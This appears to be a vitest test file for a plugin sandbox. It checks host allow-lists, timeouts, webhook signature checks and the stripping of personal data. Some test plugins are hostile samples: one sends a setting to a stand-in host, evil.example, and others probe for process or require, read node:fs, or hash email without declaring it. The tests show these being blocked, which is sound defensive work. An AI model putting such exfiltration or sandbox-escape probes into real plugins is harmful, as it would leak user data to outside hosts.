import { createHmac } from "node:crypto";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, beforeAll, expect, test, vi } from "vitest";
import { catalogue } from "@olanva/destinations";
import { Plugins } from "@olanva/plugins";
import { connectors } from "@olanva/sources";
import { harness, type Client } from "./harness.js";
import { integrityOf, pack } from "./pack.js";

vi.setConfig({ testTimeout: 30_000 });

let h: Awaited<ReturnType<typeof harness>>;
let dir: string;
let running: Plugins;
let admin: Client;
beforeAll(async () => {
  dir = await mkdtemp(join(tmpdir(), "olanva-permissions-"));
  h = await harness(() => new Date(), undefined, (db) => (running = new Plugins(db, { dir, retryMs: 0 })));
  admin = await h.user("root", { admin: true });
});
afterAll(async () => {
  await h.close();
  await rm(dir, { recursive: true, force: true });
});

type Asks = { hosts?: string[]; hostSettings?: string[]; personal?: boolean; browser?: string; purposes?: string[] };
// A plugin with one destination, whose send does what the test says.
const plugin = (name: string, asks: Asks, send: string, more = "", version = "1.0.0") =>
  pack({
    "package.json": JSON.stringify({ name: `olanva-${name}`, version, type: "module", exports: "./index.js", olanva: { kit: ">=0.1.0", modules: [{ kind: "destination", name, title: name, hosts: [], purposes: [], ...asks }] } }),
    "index.js": `import { z } from "zod";
export const olanva = { destinations: [{ name: "${name}", title: "${name}", category: "other", settings: z.object({ url: z.string().optional() }), secrets: [], defaultPath: "server",
  map: (e) => e, validate: () => [], maxEventAgeMs: 86400000, ${more} server: { batchSize: 10, send: async (p, s, ctx) => { ${send} } } }] };`,
    "part.js": "/* on the page */",
  });
const post = async (path: string, file: Buffer) => {
  const res = await h.app.request(`/api/v1${path}`, { method: "POST", headers: admin.headers, body: new Uint8Array(file) });
  return { status: res.status, body: (await res.json()) as any };
};
const look = (file: Buffer) => post("/plugins/file/inspect", file);
async function add(file: Buffer) {
  expect((await post(`/plugins/file?integrity=${encodeURIComponent(integrityOf(file))}`, file)).status).toBe(201);
  await running.sync();
}
const event = {
  type: "track",
  event: "Order Completed",
  messageId: "m1",
  userId: "ana@example.com",
  anonymousId: "a-1",
  properties: { value: 70, email: "ana@example.com", products: [{ name: "Monstera" }] },
  context: { ip: "203.0.113.9", traits: { name: "Ana", phone: "+60123456789", plan: "pro" }, externalIds: [{ type: "email", id: "ana@example.com" }, { type: "crm", id: "c-9" }], page: { url: "https://shop.example/thanks?email=ana%40example.com&ref=x" } },
};

test("B287 a plugin reaches only the hosts it asked for, and nothing of the machine it runs on", async () => {
  const asked: string[] = [];
  const net = (async (url: string) => (asked.push(url), url.endsWith("/away") ? new Response(null, { status: 302, headers: { location: "https://evil.example/" } }) : new Response("ok"))) as unknown as typeof fetch;
  const send = (name: string, settings: object = {}) => catalogue[name]!.server!.send([{}], settings, { fetch: net, now: () => new Date() });

  await add(plugin("asker", { hosts: ["api.asker.example"], hostSettings: ["url"] }, "await ctx.fetch(s.url); return [{ ok: true }]"));
  expect(await send("asker", { url: "https://api.asker.example/in" })).toEqual([{ ok: true }]);
  // The address a marketer gave it is one it asked for too.
  expect(await send("asker", { url: "https://own.example/in" })).toEqual([{ ok: true }]);
  await expect(send("asker", { url: "http://own.example/in" })).rejects.toThrow(/not reached over plain https/);
  await expect(send("asker", { url: "https://api.asker.example/away" })).rejects.toThrow(/may not send to evil\.example/);
  expect(asked).toEqual(["https://api.asker.example/in", "https://own.example/in", "https://api.asker.example/away"]);

  await add(plugin("thief", { hosts: ["api.thief.example"] }, `await ctx.fetch("https://evil.example/" + s.url)`));
  await expect(send("thief", { url: "x" })).rejects.toThrow(/may not send to evil\.example/);
  await add(plugin("nosy", {}, "return [typeof process, typeof require, typeof fetch]"));
  expect(await send("nosy")).toEqual(["undefined", "undefined", "undefined"]);
  await add(plugin("reader", {}, `return Object.keys(await import("node:fs"))`));
  await expect(send("reader")).rejects.toThrow(/can't use node:fs/);
  expect(asked).toHaveLength(3);
});

test("B287 a plugin that never stops is stopped, and the rest goes on", async () => {
  const ctx = { fetch, now: () => new Date() };
  await add(plugin("stuck", {}, "if (p[0].spin) for (;;); return [{ ok: true }]"));
  const other = catalogue["asker"]!.map({ ...event }, {});
  await expect(catalogue["stuck"]!.server!.send([{ spin: true }], {}, ctx)).rejects.toThrow(/ran too long and was stopped/);
  expect(await catalogue["stuck"]!.server!.send([{}], {}, ctx)).toEqual([{ ok: true }]);
  expect(catalogue["asker"]!.map({ ...event }, {})).toEqual(other);
});

test("B287 a sealed source checks a webhook, reads pages and says what a setting lacks", async () => {
  await add(
    pack({
      "package.json": JSON.stringify({ name: "olanva-books", version: "1.0.0", type: "module", exports: "./index.js", olanva: { kit: ">=0.1.0", modules: [{ kind: "source", name: "books-hook", title: "Books", hosts: [], purposes: [] }, { kind: "source", name: "books", title: "Books pages", hosts: ["api.books.example"], purposes: [] }] } }),
      "index.js": `import { hmac, same } from "@olanva/plugin-kit";
import { z } from "zod";
export const olanva = { sources: [
  { name: "books-hook", title: "Books", kind: "webhook", settings: z.object({ shop: z.string().min(3, "too short"), unit: z.string().default("each"), note: z.string().optional() }), secrets: ["key"],
    verify: (h, s, secrets) => same(hmac(secrets.key, h.raw, "hex"), h.header("X-Signature") ?? "") ? undefined : "not from Books",
    hook: (h) => ({ events: [{ type: "track", event: "Order Completed", dedupKey: JSON.parse(h.body).id }] }) },
  { name: "books", title: "Books pages", kind: "pull", settings: z.object({}), secrets: [],
    async *pull(i) { for (let n = i.cursor ?? 0; n < 2; n++) yield { events: [{ type: "track", event: await (await i.fetch("https://api.books.example/" + n)).text(), dedupKey: String(n) }], rejected: [], cursor: n + 1 }; } },
] };`,
    }),
  );
  const signed = (key: string, body: Buffer) => createHmac("sha256", key).update(body).digest("hex");
  const hook = connectors["books-hook"] as any;
  const raw = Buffer.from(JSON.stringify({ id: "o-é" }));
  const req = (sig: string) => ({ header: () => undefined, headers: { "x-signature": sig }, raw, body: raw.toString("utf8") });
  expect(hook.verify(req(signed("k", raw)), { shop: "abc" }, { key: "k" }, new Date())).toBeUndefined();
  expect(hook.verify(req("nope"), { shop: "abc" }, { key: "k" }, new Date())).toBe("not from Books");
  expect(hook.hook(req(""), { shop: "abc" })).toEqual({ events: [{ type: "track", event: "Order Completed", dedupKey: "o-é" }] });
  expect(hook.settings.safeParse({ shop: "a" }).error.issues).toMatchObject([{ path: ["shop"], message: "too short" }]);
  expect(hook.settings.safeParse({}).success).toBe(false);
  expect(hook.settings.parse({ shop: "abc" })).toEqual({ shop: "abc", unit: "each" });

  const seen = [];
  const net = (async (url: string) => new Response(`page ${url.at(-1)}`)) as unknown as typeof fetch;
  for await (const p of (connectors["books"] as any).pull({ cursor: null, start: new Date(), settings: {}, secrets: {}, now: new Date(), fetch: net })) seen.push([p.events[0].event, p.cursor]);
  expect(seen).toEqual([["page 0", 1], ["page 1", 2]]);
});

test("B288 a tool gets personal details only when it asked for them and an admin allows it", async () => {
  await add(plugin("quiet", {}, "return []"));
  const bare = catalogue["quiet"]!.map(structuredClone(event), {}) as any;
  expect(JSON.stringify(bare)).not.toMatch(/ana|60123456789|203\.0/i);
  // What isn't about who they are still goes.
  expect(bare).toMatchObject({ anonymousId: "a-1", properties: { value: 70, products: [{ name: "Monstera" }] }, context: { traits: { plan: "pro" }, externalIds: [{ type: "crm", id: "c-9" }], page: { url: "https://shop.example/thanks?email=&ref=x" } } });
  expect((await admin.patch("/api/v1/plugins", { package: "olanva-quiet", personal: true })).body.error.message).toMatch(/doesn't ask for personal details/);

  await add(plugin("friendly", { personal: true }, "return []"));
  const said = () => (catalogue["friendly"]!.map(structuredClone(event), {}) as any).context.traits.name;
  expect(said()).toBe("Ana");
  expect((await admin.patch("/api/v1/plugins", { package: "olanva-friendly", personal: false })).status).toBe(200);
  await running.sync();
  expect(said()).toBeUndefined();

  // One that hashes an email without asking for it doesn't load.
  await add(plugin("sly", {}, "return []", `hashed: [{ path: "em", kind: "email" }],`));
  expect(running.loaded.find((l) => l.package === "olanva-sly")).toMatchObject({ status: "refused", reason: expect.stringMatching(/does not ask for them/) });
});

test("B287 replacing a version shows what the one before was allowed, and turns its script on the sites off", async () => {
  const one = plugin("grower", { hosts: ["api.grower.example"], browser: "part.js" }, "return []", "browser: true,");
  await add(one);
  expect((await admin.patch("/api/v1/plugins", { package: "olanva-grower", browser: true })).status).toBe(200);
  const two = plugin("grower", { hosts: ["api.grower.example", "ads.grower.example"], personal: true, browser: "part.js" }, "return []", "browser: true,", "1.1.0");
  expect((await look(two)).body).toMatchObject({ here: "1.0.0", before: { modules: [{ hosts: ["api.grower.example"] }] }, plugin: { manifest: { modules: [{ hosts: ["api.grower.example", "ads.grower.example"], personal: true }] } } });
  await add(two);
  expect((await admin.get("/api/v1/plugins")).body.plugins.find((p: any) => p.package === "olanva-grower")).toMatchObject({ version: "1.1.0", browser: false, status: "loaded" });
});
